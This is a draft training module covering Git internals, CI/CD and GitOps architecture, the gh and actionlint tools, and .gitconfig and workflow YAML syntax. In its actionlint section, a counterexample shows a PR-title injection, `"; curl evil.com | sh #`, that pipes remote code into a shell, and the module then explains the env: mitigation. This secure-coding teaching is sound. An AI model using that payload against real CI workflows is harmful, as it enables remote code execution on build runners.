# M1: Version Control, CI/CD, and Engineering Operations

> **Domain**: M — Version Control, CI/CD, and Engineering Operations  
> **Status**: `Drafting`  
> **Competency Target**: Levels 1–5 (Git internals, collaborative workflows, CI/CD pipelines, IPAM, ADRs, topology documentation, runbooks, incident response)  
> **Prerequisites**: Linux filesystem & permissions, SSH fundamentals, YAML/JSON/INI syntax, basic TCP/IP & CIDR subnetting

---

## 1. Introduction and Problem Definition

### 1.1 What This Subject Is
This module covers three tightly coupled pillars of modern systems engineering:
1. **Distributed Version Control (Git)**: Content-addressable storage of source code, infrastructure-as-code (IaC), and operational documentation, enabling deterministic history, branching, cryptographic verification, and collaborative review.
2. **Continuous Integration and Continuous Delivery/Deployment (CI/CD)**: Automated pipelines that build, lint, test, scan, package, and deploy changes from version control to production environments with repeatable provenance.
3. **Engineering Operations**: The operational discipline that keeps infrastructure legible, auditable, and recoverable—encompassing **IP Address Management (IPAM)**, **Architecture Decision Records (ADRs)**, **network topology diagrams**, **operational runbooks**, **change management**, and **blameless postmortems**.

### 1.2 The Problems They Solve
Without disciplined version control, CI/CD, and operational documentation, infrastructure degrades into **snowflake servers** and **tribal knowledge**:
- **Configuration drift & lost history**: Manual edits on production hosts (`/etc/nginx/nginx.conf.bak2`) leave no audit trail of *who* changed *what*, *when*, or *why*, making rollback guesswork.
- **Integration hell & "works on my machine"**: Unverified changes merged directly into production break builds, introduce regressions, or leak credentials.
- **Address collisions & undocumented topologies**: Ad-hoc IP allocation in spreadsheets causes overlapping CIDR blocks, duplicate gateway IPs, and outages during network expansion.
- **Architectural amnesia**: Future engineers reverse-engineer *why* BGP or PostgreSQL was configured a certain way because the trade-offs were never recorded.
- **Repeat incidents**: Blaming operators ("human error") rather than fixing systemic gaps in tooling, runbooks, and guardrails guarantees the same outage recurs.

### 1.3 Alternatives and Why Git + Docs-as-Code Won
| Era / Paradigm | Example Tools | Limitations Solved by Modern Approach |
| :--- | :--- | :--- |
| **Local / Delta VCS** | RCS, SCCS | Single-machine file locking; no network collaboration. |
| **Centralized VCS** | CVS, Subversion (SVN), Perforce | Single point of failure on central server; branching/merging is expensive; offline commits impossible. |
| **Distributed VCS (DVCS)** | **Git**, Mercurial, Bazaar | Every clone is a full repository; O(1) local branching; cryptographic integrity via content-addressable DAGs. |
| **Manual / Scripted Ops** | `scp` + ad-hoc Bash, wiki pages | Wikis rot out of sync with reality; manual deployments lack atomic rollback or provenance. |
| **GitOps & Docs-as-Code** | Git + GitHub Actions / GitLab CI + Flux/ArgoCD + Mermaid/ADRs | Infrastructure state, CI pipelines, IPAM data, and architecture docs live in the same reviewed, versioned workflow. |

---

## 2. History and Terminology

### 2.1 Evolution and Design Decisions
- **Git (2005)**: Created by Linus Torvalds in 10 days after the Linux kernel project lost free access to BitKeeper. Key design constraints: distributed operation, cryptographic integrity against silent corruption/tampering, non-linear branching/merging at scale, and speed on local disk. Instead of storing file-by-file deltas like SVN, Git stores **snapshots** of the entire repository tree as immutable objects.
- **CI/CD (2000s–2020s)**: Evolved from CruiseControl and Jenkins (imperative, GUI-configured build servers) to **Pipeline-as-Code** (`.gitlab-ci.yml`, `.github/workflows/*.yml`), ephemeral container-based runners, OIDC workload identity, and **GitOps** (coined by Weaveworks in 2017).
- **Engineering Operations**: Borrowed **ADRs** (popularized by Michael Nygard in 2011), **Blameless Postmortems** (adapted from aviation/healthcare human-factors engineering and Google SRE), and **NetBox/YAML IPAM** to replace static spreadsheets and stale Visio diagrams.

### 2.2 Version Control, Pipeline Architecture, and Operational Disciplines
Modern systems engineering operationalizes infrastructure, code, and documentation through deterministic version control and automated reconciliation:
- **Content-Addressable Object Database**: Git's internal storage layer located in `.git/objects/`. Objects are cryptographically hashed and indexed by their SHA-1 or SHA-256 digest (`OID`), making repository history tamper-proof and immutable.
- **Git Object Primitives (`Blob`, `Tree`, `Commit`)**: The three fundamental structural objects. A **Blob** stores raw unformatted file bytes without metadata. A **Tree** maps filenames, UNIX execution modes, and child blob/tree OIDs (representing directories). A **Commit** encapsulates a root tree pointer, parent commit links, author metadata, and cryptographic signatures.
- **References and Symbolic Pointers (`Ref` & `HEAD`)**: Mutable human-readable pointers (`refs/heads/main`) holding a specific 40 or 64 character object hash. `HEAD` is a symbolic reference indicating the currently active branch or detached commit state.
- **Staging Index (`.git/index`)**: A critical binary cache holding the proposed next tree state alongside file `stat()` metadata, decoupling working directory edits from commit generation.
- **Directed Acyclic Graph (`DAG`)**: The mathematical structure of Git history formed by commits referencing their immediate parents backwards in time, facilitating rapid branch isolation and three-way merging.
- **Continuous Integration & Delivery (`CI` / `CD`)**: Automated delivery pipelines. CI validates every code push via compilation, static linting, unit testing, and vulnerability auditing. CD packages verified artifacts and orchestrates staged promotions to target environments.
- **Reconciled Infrastructure as Code (`GitOps`)**: An operational model wherein Git serves as the single source of truth for declared system state. In-cluster reconciliation controllers continuously audit live infrastructure and converge discrepancies back to the Git baseline.
- **IP Address Management (`IPAM`) & Architecture Records (`ADR`)**: Operational sources of truth. Modern teams maintain network topology and subnet allocation programmatically via NetBox or structured YAML definitions, while Architecture Decision Records document significant technical milestones, trade-offs, and operational decisions in immutable, versioned markdown files.
- **Runbooks & Blameless Postmortems**: Operational procedures for maintenance or failovers, complemented by structured incident reviews analyzing systemic safeguards rather than individual operator fault.

---

## 3. Fundamentals

### 3.1 Content-Addressable Storage & Cryptographic Hashing
Git is fundamentally a **content-addressable filesystem** layered with a VCS UI. Every object is serialized with a header:

```text
<type> <size_in_bytes>\0<raw_content>
```

For example, a file containing `hello\n` (6 bytes) becomes:
```text
blob 6\0hello\n
```
Git computes the cryptographic hash (SHA-1 by default, 160-bit / 40 hex chars; or SHA-256 when initialized with `--object-format=sha256`, 256-bit / 64 hex chars), compresses the payload with `zlib` (`deflate`), and writes it to `.git/objects/<first-2-hex>/<remaining-hex>`.

Because the OID depends on the exact byte sequence (including parent OIDs in commits):
- **Deduplication**: Identical files across branches or commits share a single blob object.
- **Tamper Evidence**: Modifying any historical file, timestamp, or parent pointer invalidates the commit OID and every descendant commit OID in the DAG.
- **SHA-1 Collision Resistance**: Following the 2017 SHAttered attack, Git hardened SHA-1 with `sha1dc` (collision detection) and introduced full SHA-256 support (`extensions.objectFormat = sha256`).

### 3.2 The Commit Graph (DAG) and Branching Math
Commits form a **Directed Acyclic Graph (DAG)** where edges point from child to parent:
- **Root commit**: 0 parents.
- **Normal commit**: 1 parent.
- **Merge commit**: 2 or more parents (octopus merge if >2).

A **branch** in Git is not a copy of files—it is a mutable 41-byte text file containing a commit OID. Moving a branch (`git commit`, `git reset`) simply updates that pointer.

#### Fast-Forward vs. 3-Way Merge vs. Rebase
```mermaid
flowchart LR
    subgraph "Fast-Forward Merge"
        A1((C1)) --> A2((C2)) --> A3((C3))
        style A3 fill:#d4edda,stroke:#28a745
    end
```
```mermaid
flowchart LR
    subgraph "3-Way Merge (Diverged)"
        B1((C1: Base)) --> B2((C2: main))
        B1 --> B3((C3: feat))
        B2 --> B4((C4: Merge))
        B3 --> B4
    end
```

- **Fast-Forward (`--ff`)**: Possible when `main` is a direct ancestor of `feature`. Git simply advances the `main` pointer to `C3` without creating a merge commit.
- **3-Way Merge (`--no-ff` or diverged)**: Git finds the **Lowest Common Ancestor (LCA)** `C1` (the *merge base*) and computes a 3-way diff between `C1` (base), `C2` (ours), and `C3` (theirs), producing a new merge commit `C4` with two parents (`C2` and `C3`).
- **Rebase**: Replays commits from `feature` (`C3`) onto the tip of `main` (`C2`) by generating new commit objects (`C3'`) with new OIDs and `C2` as parent. **Golden Rule**: Never rebase commits that have already been pushed to a shared branch others base work on, because rewriting OIDs forces divergent history.

#### Engineering Trade-Offs: Rebase vs. Merge (vs. Squash-and-Merge)

| Dimension | 3-Way Merge (`--no-ff`) | Rebase (`git rebase`) | Squash-and-Merge |
| :--- | :--- | :--- | :--- |
| **History Shape** | Preserves exact branch topology and merge-commit boundaries. | Strictly linear commit chain; no merge commits. | Strictly linear; collapses entire PR into 1 commit on `main`. |
| **`git bisect` & Revert** | `git bisect` can hit broken intermediate feature commits; reverting a PR is a single `git revert -m 1 <merge_oid>`. | Every commit can be tested cleanly if commits are atomic; reverting a multi-commit feature requires reverting a range. | Single atomic commit per PR makes `git bisect` and `git revert` trivial. |
| **Cryptographic Signatures** | Preserves original developer commit signatures untouched. | Rewrites commit OIDs, invalidating old signatures (must re-sign during rebase). | Creates a new commit signed by the forge/merger, losing individual commit signatures. |
| **Conflict Resolution** | Resolved once in the merge commit. | May require resolving conflicts repeatedly per replayed commit (mitigated by `git rerere`). | Resolved once at squash time. |

**Decision Rule:** Use **Merge (`--no-ff`)** for release branches and regulated environments needing immutable commit provenance; use **Rebase** locally to clean up feature branches before opening a PR; use **Squash-and-Merge** on fast-moving teams where PRs are the unit of review and revert.

### 3.3 CI/CD Pipeline Model
A CI/CD pipeline is a **stateless, deterministic DAG of jobs** triggered by VCS events (`push`, `pull_request`, `tag`, `schedule`):

```text
[Commit / PR] -> [Build & Unit Test] -> [Lint & SAST/SCA] -> [Package & Sign (OCI/SBOM)] -> [Deploy Staging] -> [Gate / Canary -> Prod]
```

Key principles:
- **Shift-Left Verification**: Catch syntax, lint, secret leaks, and unit test failures in seconds before human review.
- **Build Once, Deploy Many**: Compile/package an immutable artifact (e.g., OCI image referenced by `@sha256:...` digest) once, then promote that exact digest across staging and production.
- **Idempotency & Ephemerality**: Runners start from a clean state so builds never depend on leftover workspace files.

### 3.4 Engineering Operations Foundations
- **IPAM**: Treats IP space as finite, hierarchical resources (`Aggregate -> Supernet/Prefix -> Subnet -> IP Address`), scoped by **VRF** (Virtual Routing and Forwarding) to allow RFC 1918 reuse across isolated tenants/environments without collision.
- **Docs-as-Code**: Operational artifacts (ADRs, topology diagrams, runbooks) live in Git, undergo PR review, and are validated by CI linters (Markdown, YAML, Mermaid syntax).

---

## 4. Architecture

### 4.1 Git Repository Layout (`.git/`)
```text
.git/
├── HEAD                  # Symbolic ref: "ref: refs/heads/main" (or raw OID if detached)
├── config                # Repository-local configuration (INI format)
├── description           # Used by gitweb
├── index                 # Binary staging area (DIRC)
├── hooks/                # Client/server-side hook scripts (pre-commit, pre-receive, etc.)
├── info/
│   ├── exclude           # Local-only gitignore patterns
│   └── refs              # Dumb HTTP protocol ref cache
├── logs/                 # Reflogs (local history of where HEAD and branches pointed)
│   ├── HEAD
│   └── refs/heads/main
├── objects/
│   ├── info/             # Alternates, commit-graph, packs list
│   ├── pack/             # Compressed packfiles (.pack) and indexes (.idx)
│   └── [00-ff]/          # Loose objects (2-char prefix directory + 38-char filename)
└── refs/
    ├── heads/            # Local branches
    ├── remotes/          # Remote-tracking branches (e.g., origin/main)
    └── tags/             # Lightweight and annotated tag pointers
```

### 4.2 Git Four-Object Data Model
```mermaid
flowchart TD
    TAG["Tag Object (v1.0.0)\nobject: C2\ntagger: Alice\nPGP/SSH sig"] --> C2
    HEAD["HEAD -> refs/heads/main"] --> C2
    C2["Commit C2\ntree: T2\nparent: C1\nauthor: Bob"] --> C1["Commit C1\ntree: T1\nparent: (none)"]
    C2 --> T2["Tree T2\n100644 blob B2 README.md\n040000 tree T3 src/"]
    T2 --> B2["Blob B2\n'# Project...'"]
    T2 --> T3["Tree T3\n100644 blob B3 main.py"]
    T3 --> B3["Blob B3\n'print(1)'"]
```

### 4.3 CI/CD & GitOps Control Plane Architecture
```mermaid
flowchart LR
    Dev["Engineer (SSH/GPG Signed Commit)"] -->|git push| Git["Git Forge (GitHub/GitLab/Gitea)"]
    Git -->|Webhook / Event| Runner["CI Runner (Ephemeral Container/VM)"]
    Runner -->|OIDC Token Exchange| Cloud["Cloud / Vault / Registry"]
    Runner -->|Push Signed OCI + SBOM| Reg["Artifact Registry"]
    GitOps["GitOps Controller (Flux/ArgoCD)"] -->|Poll/Watch Config Repo| Git
    GitOps -->|Reconcile Desired State| Cluster["Production Infrastructure / K8s"]
```

- **Push-based CD**: CI runner authenticates to target servers (via SSH or OIDC) and pushes changes. Simple, but CI runner holds broad deployment credentials.
- **Pull-based GitOps**: An in-cluster controller (ArgoCD, Flux) pulls signed manifests from Git and reconciles drift continuously. Production credentials never leave the target environment.

### 4.4 Monorepo vs. Polyrepo Architecture & Engineering Trade-Offs
| Dimension | Monorepo | Polyrepo |
| :--- | :--- | :--- |
| **Atomic Cross-Service Changes** | Single commit updates API schema + all consumers. | Requires coordinated multi-repo PRs and versioned releases. |
| **Access Control** | Coarse at repo level; relies on `CODEOWNERS` and path rules. | Native per-repository ACLs and branch protections. |
| **CI/CD Complexity** | Requires path-filtered triggers, affected-target graph, and remote caching. | Simple per-repo pipelines; harder end-to-end integration testing. |
| **Git Scaling** | Needs sparse-checkout, partial clones (`--filter=blob:none`), commit-graph. | Small repos; fast `git status` and clones by default. |
| **Blast Radius & Autonomy** | Shared CI queue/tooling issues can block all teams; enforces unified standards. | Teams choose independent release cadences, languages, and CI tooling, at the cost of dependency drift. |

**Decision Rule:** Choose a **Monorepo** when tightly coupled services share schemas/libraries and an organization can invest in path-filtered CI and `CODEOWNERS` governance (e.g., unified infrastructure-as-code + IPAM + Ansible/Terraform repos). Choose **Polyrepo** when independent teams own loosely coupled services with strict compliance/ACL boundaries or distinct release lifecycles.

---

## 5. Internal Mechanisms

### 5.1 Loose Objects, zlib Compression, and Packfiles
When you run `git add file.txt`, Git hashes `blob <len>\0<bytes>`, compresses it via `zlib` (`Z_BEST_SPEED` or configured `core.compression`), and writes it atomically using a temporary file + `rename(2)` syscall into `.git/objects/XX/YYYY...`.

Storing thousands of full snapshots as loose objects wastes disk space. Periodically (`git gc` or `git repack -a -d`), Git packs objects into **packfiles** (`.git/objects/pack/pack-<hash>.pack` + `.idx`):
- Objects are sorted by type, filename, and size so similar versions sit adjacent.
- **Delta compression**: Rather than storing two 100 KB blobs, Git stores the newest version in full and older versions as binary deltas (`OFS_DELTA` or `REF_DELTA` instructions: `COPY` + `INSERT`).
- **Pack Index (`.idx`)**: Maps sorted OIDs to byte offsets inside `.pack` using a 256-entry fanout table for O(log N) binary search, avoiding linear scans.
- **Reachability Bitmaps (`.bitmap`)**: Precomputed bitsets accelerating `git clone` and `git fetch` object enumeration on busy servers.

### 5.2 The Index (`.git/index`) and `stat()` Cache
The index is a binary file beginning with the 4-byte magic signature `DIRC` (Directory Cache), version number (2, 3, or 4), and entry count. Each entry records:
- `ctime`, `mtime`, `dev`, `ino`, `mode`, `uid`, `gid`, `file size` (from `lstat(2)`)
- Object OID (20 or 32 bytes)
- Flags + relative path

When you run `git status`, Git calls `lstat(2)` on working tree files and compares `mtime`/`size`/`ino` against the index. If unchanged, Git **skips** reading and hashing the file—making `git status` fast even on large repositories.

### 5.3 Refs, `HEAD`, `packed-refs`, and Reflogs
- **`HEAD`**: Normally contains `ref: refs/heads/main\n`. When you checkout a raw commit OID or tag (`git checkout v1.0.0`), `HEAD` contains the 40/64-hex OID directly (**detached HEAD**). New commits update `HEAD` directly, not any branch, risking garbage collection once you switch away.
- **`packed-refs`**: Repositories with thousands of tags/branches consolidate loose ref files into `.git/packed-refs` to avoid thousands of `open(2)`/`read(2)` syscalls. Loose refs in `.git/refs/` always override `packed-refs`.
- **Reflogs (`.git/logs/`)**: Local-only append-only logs recording every movement of `HEAD` and branch refs (e.g., `reset`, `rebase`, `checkout`). Reflogs are the primary safety net for recovering "lost" commits before `git gc` prunes unreachable objects (default expiration: 90 days for reachable, 30 days for unreachable via `gc.reflogExpireUnreachable`).

### 5.4 Network Transport Protocols (Smart HTTP & SSH)
Git uses two-phase pack negotiation:
1. **Discovery**: Client queries server refs (`git-upload-pack` for fetch/clone, `git-receive-pack` for push).
2. **Negotiation & Pack Transfer**: Client sends `want <oid>` and `have <oid>` lines so the server computes the minimal set of missing objects, generates a thin packfile on the fly, and streams it over `stdout`/HTTP body with sideband multiplexing (channel 1: pack data, channel 2: progress `stderr`, channel 3: fatal error).

### 5.5 CI/CD Execution Lifecycle & OIDC Federation
1. **Trigger & Checkout**: Runner clones repo (often shallow `--depth=1` or partial) at exact commit SHA.
2. **Container Isolation**: Each job runs in a fresh OCI container or microVM (e.g., Firecracker) with workspace mounted.
3. **OIDC Token Exchange**: Instead of storing long-lived AWS/GCP/Vault keys in CI secrets, the CI control plane signs a short-lived JWT (`sub`, `repository`, `ref`, `environment`) using its OIDC issuer key. The runner exchanges this JWT with Cloud STS/Vault for temporary scoped credentials.

---

## 6. Dependencies

| Component | Required OS / External Dependencies | Why Required |
| :--- | :--- | :--- |
| **`git` CLI** | `zlib`, `libcurl` (HTTPS), `openssl`/`gnutls`, `expat` (WebDAV), `pcre2` (regex), `openssh-client` | Object compression, HTTPS transport, TLS/crypto, regex grep, SSH transport (`ssh` subprocess). |
| **Commit/Tag Signing** | `gnupg` (`gpg`) or `openssh-client` (`ssh-keygen` ≥ 8.2) | Cryptographic signature creation and verification against trust store / `allowedSignersFile`. |
| **Git Server (SSH)** | `openssh-server`, dedicated `git` user, `git-shell` | Restricted login shell allowing only `git-upload-pack`, `git-receive-pack`, `git-upload-archive`. |
| **CI/CD Runner** | Container runtime (`docker` / `podman` / `containerd`), outbound HTTPS (443) to forge & registries, DNS | Isolated job execution, pulling build images, reporting job logs and artifacts. |
| **Docs-as-Code / IPAM** | Python/Node/Go linters (`yamllint`, `markdownlint`, `mermaid-cli` or `mkdocs`), NetBox/PostgreSQL (if dynamic IPAM) | Automated syntax validation of configs, topologies, ADRs, and prefix uniqueness checks. |

---

## 7. Command-Line Interface

### 7.1 13-Dimension Quick Reference (`git` and `gh` / CI Tools)

#### `git` (13-Dimension Summary)
1. **Binary identity:** `/usr/bin/git` (pkg `git` on Debian/Ubuntu, `git-core`/`git` on RHEL/Rocky/Fedora).
2. **Purpose:** High-level **porcelain** workflows (branching, merging, rebasing, pushing) and low-level **plumbing** primitives (object/tree/index/ref manipulation).
3. **Syntax grammar:** `git [-C <path>] [-c <name>=<value>] [--git-dir=<path>] [--work-tree=<path>] <command> [<args>]` (`--` separates refs from paths).
4. **Key options & modifiers:** `-C <dir>`, `-c key=val`, `--no-pager` (`-P`), `log --oneline --graph --decorate`, `status -sb`, `cat-file -p <oid>`, `rev-parse HEAD`, `reset --soft|--mixed|--hard`.
5. **Input:** Refspecs, OIDs, paths, patch streams via `stdin`; env vars (`GIT_DIR`, `GIT_WORK_TREE`, `GIT_SSH_COMMAND`, `GIT_TRACE=1`); config hierarchy (`/etc/gitconfig`, `~/.gitconfig`, `.git/config`).
6. **Output:** `stdout` (diffs, logs, `--porcelain=v2`, `-z` NUL-delimited); `stderr` (progress, remote sideband `remote: ...`, fatal errors).
7. **Side effects:** Mutates `.git/objects/`, `.git/index`, `.git/refs/`, `.git/HEAD`, `.git/logs/`, and working tree; `git push` mutates remote refs and triggers hooks/CI.
8. **Permissions:** Unprivileged user; `safe.directory` check blocks operating on repos owned by a different UID.
9. **Exit status:** `0` success; `1` non-fatal (`diff --exit-code` found diffs, `merge` conflict, `grep` no match); `128` fatal (not a repo, invalid ref, auth failure, `index.lock`, `safe.directory`); `129` CLI syntax error.
10. **Verification:** `git fsck --full`, `git rev-parse --verify <ref>`, `git log --show-signature -1`.
11. **Error diagnosis:** `dubious ownership` → `safe.directory`; `non-fast-forward` → `git fetch` + `rebase`/`merge`; `index.lock: File exists` → verify no active `git` PID, then remove lock.
12. **Discovery:** `git help <cmd>`, `man git-<cmd>`, `git <cmd> -h`, `apropos git`.
13. **Distribution notes:** RHEL 8 ships older Git (2.31/2.39) lacking SSH signing (`>= 2.34`) or `zdiff3` (`>= 2.35`).

#### `gh` & `actionlint` (13-Dimension Summary)
- **`gh`** (`/usr/bin/gh`, pkg `gh` from GitHub CLI repo / EPEL):
  - **Purpose:** Manage GitHub PRs, issues, OIDC/repo secrets, and GitHub Actions workflow runs from the terminal or CI scripts.
  - **Syntax:** `gh <command> <subcommand> [FLAGS]` (e.g., `gh pr create`, `gh run watch`, `gh api`).
  - **Input/Output:** Reads `GH_TOKEN` / `~/.config/gh/hosts.yml`; supports `--json <fields>` + `--jq <expr>` for deterministic scripting.
  - **Exit status:** `0` success; `1` error; `2` command cancelled; `4` authentication required.
- **`actionlint`** (`/usr/local/bin/actionlint`, standalone Go binary):
  - **Purpose:** Static analyzer for `.github/workflows/*.yml` (validates YAML schema, `${{ ... }}` expression types, runner labels, and embedded `run:` shell scripts via `shellcheck`).
  - **Exit status:** `0` valid; `1` lint errors found; `2` CLI/file error.

---

### 7.2 Primary Command Pedagogy (10-Part Deep Dives)

#### 7.2.1 `git`
- **A. Problem & Motivation:** Ad-hoc file copies (`file.conf.bak`) cannot answer who changed a line, why it changed, or how to atomically revert a multi-file change across a codebase. `git` solves this with a cryptographic content-addressable DAG, local `O(1)` branching, and deterministic 3-way merging/rebasing.
- **B. Command Identity:** `/usr/bin/git` (`git` / `git-core`). Dispatches to built-in or `git-*` subcommands under `/usr/lib/git-core/` (or `/usr/libexec/git-core/` on RHEL).
- **C. Syntax Grammar:**
  ```text
  git [-C <path>] [-c <key>=<value>] <subcommand> [<subcommand-options>] [--] [<pathspec>...]
  ```
- **D. Token-by-Token Explanation:**
  ```bash
  git -C /srv/infra -c merge.conflictStyle=zdiff3 rebase --onto origin/main feat/base feat/ipam
  ```
  - `git`: Invokes the Git dispatcher.
  - `-C /srv/infra`: Global option (must precede `<subcommand>`) changing directory to `/srv/infra` before executing.
  - `-c merge.conflictStyle=zdiff3`: Overrides `.gitconfig` for this single invocation so any conflict displays `|||||||` common-base context.
  - `rebase`: Subcommand replaying commits onto a new base.
  - `--onto origin/main`: Specifies the new target parent commit (`origin/main`) instead of `feat/base`.
  - `feat/base feat/ipam`: Commit range `(feat/base .. feat/ipam]`—replays only commits on `feat/ipam` that are *not* reachable from `feat/base` onto `origin/main`.
- **E. Engineering Decision Analysis:**
  - *Why `git switch` / `git restore` vs `git checkout`?* `git checkout` is overloaded (switches branches *and* overwrites working-tree files depending on arguments). `git switch <branch>` and `git restore <file>` separate branch navigation from destructive file restoration, preventing accidental data loss.
  - *Why `git push --force-with-lease` instead of `--force`?* After a local rebase, `--force` blindly overwrites the remote branch even if a teammate pushed new commits; `--force-with-lease` aborts if the remote ref does not match your local `origin/<branch>` tracking ref.
- **F. Input/Output Semantics:**
  - Machine-parseable scripting flags: `git status --porcelain=v2 -z` (NUL-terminated paths safe for filenames with spaces/newlines), `git for-each-ref --format='%(refname:short) %(objectname:short)'`.
  - Exit codes: `0` success; `1` expected non-fatal condition (`git diff --exit-code` or merge conflict); `128` fatal error (`safe.directory`, missing repo, `index.lock`).
- **G. Reproducible Execution & Observation:**
  ```text
  $ git -c merge.conflictStyle=zdiff3 log --oneline --graph --decorate -n 4
  * 9f3a1c2 (HEAD -> feat/ipam) ipam: allocate 10.10.3.0/24 for monitoring
  * 4b7d8e1 (origin/main, main) docs: add ADR-0002 wireguard mesh
  * 1c2d3e4 ipam: initial prod vrf prefixes
  ```
- **H. Variations & Counterexamples:**
  - *Counterexample (Path vs Branch Ambiguity):* If both a branch and a file are named `main`, `git checkout main` switches branches; `git checkout -- main` restores the file `main` from the index. Always use `--` in scripts to disambiguate refs from paths.
  - *Counterexample (Rebasing Public History):* Rebasing commits already merged/pulled by teammates creates duplicate commits with different OIDs, causing merge chaos on the next pull.
- **I. Verification & Troubleshooting:**
  - `git fsck --full`: Verifies SHA-1/SHA-256 integrity of every object in `.git/objects/`.
  - `git reflog -n 15`: Recovers orphaned commits after accidental `git reset --hard` or detached `HEAD`.
- **J. Discovery & Transfer:** `git help <cmd>`, `man git-<cmd>`, `man gitcore-tutorial`, `man gitrevisions` (explains `HEAD~2`, `HEAD^2`, `A..B` vs `A...B`).

#### 7.2.2 `gh` and CI Validation Tools (`actionlint`)
- **A. Problem & Motivation:** Pushing broken workflow YAML to trigger a remote CI runner wastes minutes per iteration, and manually clicking through web UIs to inspect failed job logs or create PRs breaks automation. `actionlint` catches workflow syntax, expression, and shellcheck bugs locally in <100 ms, while `gh` automates PRs, run inspection, and OIDC/environment workflows from the CLI.
- **B. Command Identity:**
  - `/usr/bin/gh` (GitHub CLI, Go binary).
  - `/usr/local/bin/actionlint` (GitHub Actions static linter, Go binary).
- **C. Syntax Grammar:**
  ```text
  gh <area> <action> [--repo OWNER/REPO] [--json FIELDS --jq EXPR] [FLAGS]
  actionlint [-color] [-shellcheck PATH] [FILES...]
  ```
- **D. Token-by-Token Explanation:**
  ```bash
  gh run view 12345678 --log-failed
  ```
  - `gh`: Invokes the GitHub CLI.
  - `run`: Targets the GitHub Actions workflow runs resource.
  - `view`: Fetches metadata and logs for a specific run.
  - `12345678`: Numeric workflow run ID (obtained from `gh run list`).
  - `--log-failed`: Filters output to **only** the failed step logs instead of dumping thousands of lines of passing setup steps.
- **E. Engineering Decision Analysis:**
  - *Why `actionlint` in `.git/hooks/pre-commit`?* `yamllint` only checks YAML syntax; it cannot catch `${{ github.evnet.pull_request }}` (typo in context property), invalid `runs-on` labels, or unquoted `$VAR` word-splitting inside `run:` blocks. `actionlint` validates all three statically before `git push`.
- **F. Input/Output Semantics:**
  - `gh` authenticates via `GH_TOKEN` env var (preferred in CI) or `~/.config/gh/hosts.yml` (interactive `gh auth login`).
  - `gh run list --json databaseId,conclusion,headBranch --jq '.[] | select(.conclusion=="failure")'` outputs filtered JSON for incident automation.
  - `actionlint` exits `0` on clean workflows, `1` on lint/type/shellcheck errors.
- **G. Reproducible Execution & Observation:**
  ```text
  $ actionlint .github/workflows/ci.yml
  .github/workflows/ci.yml:24:13: property "evnet" is not defined in object type {action: string; ...} [expression]
     24 |         if: ${{ github.evnet.pull_request }}
        |             ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
  ```
- **H. Variations & Counterexamples:**
  - *Counterexample (Expression Injection in `run:`):* Writing `run: echo "${{ github.event.pull_request.title }}"` allows an attacker to inject `"; curl evil.com | sh #` in a PR title! `actionlint` warns on untrusted context interpolation; pass untrusted values through `env:` (`TITLE: ${{ github.event.pull_request.title }}` then `echo "$TITLE"`) instead.
- **I. Verification & Troubleshooting:**
  - If `gh` fails with `HTTP 403: Resource not accessible by integration` inside GitHub Actions, check `permissions:` in the workflow YAML (e.g., `pull-requests: write` or `id-token: write`).
- **J. Discovery & Transfer:** `gh help`, `gh run --help`, `gh api --help`, `actionlint -h`. The `--json` + `--jq` pattern transfers across modern cloud CLIs (`aws --query`, `kubectl -o jsonpath`, `az --query`).

---

## 8. Configuration Language

### 8.1 `.gitconfig` (Git INI-Style Configuration Format)
- **Purpose & Parser**: Parsed on every `git` invocation by Git's internal `config.c` INI-style parser.
- **Character-Level Anatomy**:
  1. **Section & Subsection Headers**:
     - `[section]` — section names (`user`, `core`, `merge`) are **case-insensitive** and allow only alphanumeric characters, `-`, and `.`.
     - `[section "subsection"]` — subsection names (`"origin"`, `"gitdir:~/work/"`) are **case-sensitive**, enclosed in double quotes `"..."`, and preserve spaces.
  2. **Key-Value Assignment (`=`)**: `key = value` (keys are case-insensitive and must start with an alphabetic character; spaces/tabs around `=` are ignored). A bare key without `=` (`[core]\n\tbare`) evaluates as boolean `true`.
  3. **Comments & Line Continuation**: `#` or `;` starts a comment to end of line (unless inside `"..."`). A trailing `\` continues a value onto the next line.
  4. **Quoting & Escapes**: Double quotes `"..."` preserve leading/trailing whitespace and support C-style escapes (`\"`, `\\`, `\n`, `\t`).
  5. **Data Types**: Strings, Booleans (`true`/`false`, `yes`/`no`, `on`/`off`, `1`/`0`), Integers with binary SI suffixes (`k` = 1024, `m` = 1024², `g` = 1024³, e.g., `pack.windowMemory = 256m`), Paths (`~/` expands to `$HOME`).
- **Semantic-Level Evaluation**:
  - **5-Tier Scope Precedence** (lowest to highest):
    1. System: `/etc/gitconfig` (`--system`)
    2. Global: `~/.gitconfig` or `$XDG_CONFIG_HOME/git/config` (`--global`)
    3. Local: `.git/config` (`--local`)
    4. Worktree: `.git/config.worktree` (`--worktree`, if `extensions.worktreeConfig = true`)
    5. Environment / CLI: `GIT_CONFIG_PARAMETERS` / `git -c key=val`
  - **Last-Value-Wins vs. Multi-Valued Accumulation**: Single-valued keys (`user.email`, `pull.rebase`) use **last value wins**. Multi-valued keys (`remote.origin.fetch`, `safe.directory`) **accumulate** across scopes; an empty assignment (`safe.directory =`) resets the accumulated list!
  - **Conditional Includes**:
    ```ini
    [includeIf "gitdir:~/work/"]
        path = ~/.gitconfig-work
    ```
    Evaluates `includeIf` dynamically when `git` runs inside a matching repository path (trailing `/` implies `**`).
- **Validation & Error Behavior**: `git config --list --show-origin --show-scope` inspects effective values and exact source files. Syntax errors in any config file cause **fail-closed** abort with exit code `128` (`fatal: bad config line N in file ...`).

### 8.2 GitHub Actions Workflow YAML (`.github/workflows/*.yml`)
- **Purpose & Parser**: Parsed by the GitHub Actions workflow engine (YAML 1.2 subset + `${{ ... }}` expression evaluator) on webhook event receipt.
- **Character-Level Anatomy**:
  1. **Indentation & Delimiters**: Strictly **2 spaces** per level (tabs `\t` are syntax errors). Mappings use `key: value` (mandatory space after `:`); sequences use `- ` (hyphen + space).
  2. **The `on:` YAML 1.1 Trap**: In older YAML 1.1 parsers (`yamllint` / PyYAML), bare `on` / `off` / `yes` / `no` evaluate as booleans (`true`/`false`). While GitHub's YAML 1.2 parser treats `on:` as a string key, quoting `"on":` or configuring `yamllint` (`truthy: { allowed-values: ['true', 'false'], check-keys: false }`) prevents linter false positives.
  3. **Expression Delimiters (`${{ ... }}`)**: Double curly braces enter expression mode (`${{ github.ref == 'refs/heads/main' }}`). In `if:` conditionals, `${{ ... }}` is optional unless mixing expressions with literal text.
  4. **Literal Block Scalar (`|`)**: Used on `run: |` to pass multi-line shell scripts verbatim without escaping newlines; `run: |-` strips the trailing newline.
